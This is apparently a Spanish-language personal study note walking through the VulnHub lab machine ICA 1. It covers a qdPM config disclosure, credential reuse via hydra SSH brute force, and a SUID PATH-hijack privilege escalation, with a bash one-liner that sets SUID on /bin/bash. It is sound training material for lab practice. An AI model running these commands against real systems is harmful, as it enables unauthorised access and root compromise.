---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/ica-1,748/"
formato: máquina
leido: 
aliases:
  - VulnHub ICA 1
  - ICA 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-ica1

## De qué va

Máquina **ICA 1** de VulnHub (Linux, Fácil). Cadena **web → root**: **qdPM** filtra las creds de BD, la BD da passwords que reusadas por SSH dan el user, y el root es **SUID con PATH hijack**.

## Cadena en una línea

`whatweb` → **qdPM 9.2** → `searchsploit` → `core/config/databases.yml` filtra creds de MySQL → MySQL `staff` → passwords en **base64** → `hydra` SSH (users × passwords) → `travis` → SUID `/opt/get_access` llama `cat` relativo → **PATH hijacking** → `root`.

## Foothold — qdPM databases.yml → MySQL → SSH

> **Técnica:** [[qdPM - disclosure de databases.yml]] · [[MySQL - matriz de referencia]] · [[MOC - Ataques de contraseña]] · [[hydra]] · [[MOC - Ataques de contraseña]]
>
> 1. **qdPM 9.2** expone `core/config/databases.yml` → creds de MySQL (`qdpmadmin:...`).
> 2. `mysql -u qdpmadmin -h ...` → base `staff` → tablas `user`/`login` con passwords en **base64**. Las decodifico.
> 3. `hydra -L usuarios.txt -P passwords.txt ssh://...` → `travis`.
> 4. **Confirma:** `ssh travis@...`; `user.txt`.

^foothold

## Root — SUID PATH hijacking

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID)
>
> 1. `find / -perm -4000 -user root` → `/opt/get_access`. `strings` → llama `cat` por **ruta relativa**.
> 2. ```bash
>    cd /tmp; echo 'chmod u+s /bin/bash' > cat; chmod +x cat; export PATH=/tmp:$PATH
>    /opt/get_access; bash -p
>    ```
> 3. **Confirma:** shell root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[qdPM - disclosure de databases.yml]] · [[Enumeración de privesc Linux - matriz de referencia]] · [[MOC - Ataques de contraseña]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-ica1`)
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **SUID que llama binario por ruta relativa → PATH hijack** (recurre con [[@htb-magic]], [[@htb-pandora]], [[@vulnhub-darkhole1]]).

## Notas

Cadena recta de CVE de app + privesc clásico: **qdPM filtra `databases.yml`** (disclosure conocido), la BD da passwords base64, y el reúso vía hydra entra por SSH. El root es el **PATH hijacking** más repetido del set (SUID llamando `cat`/`id`/`tar` por nombre).
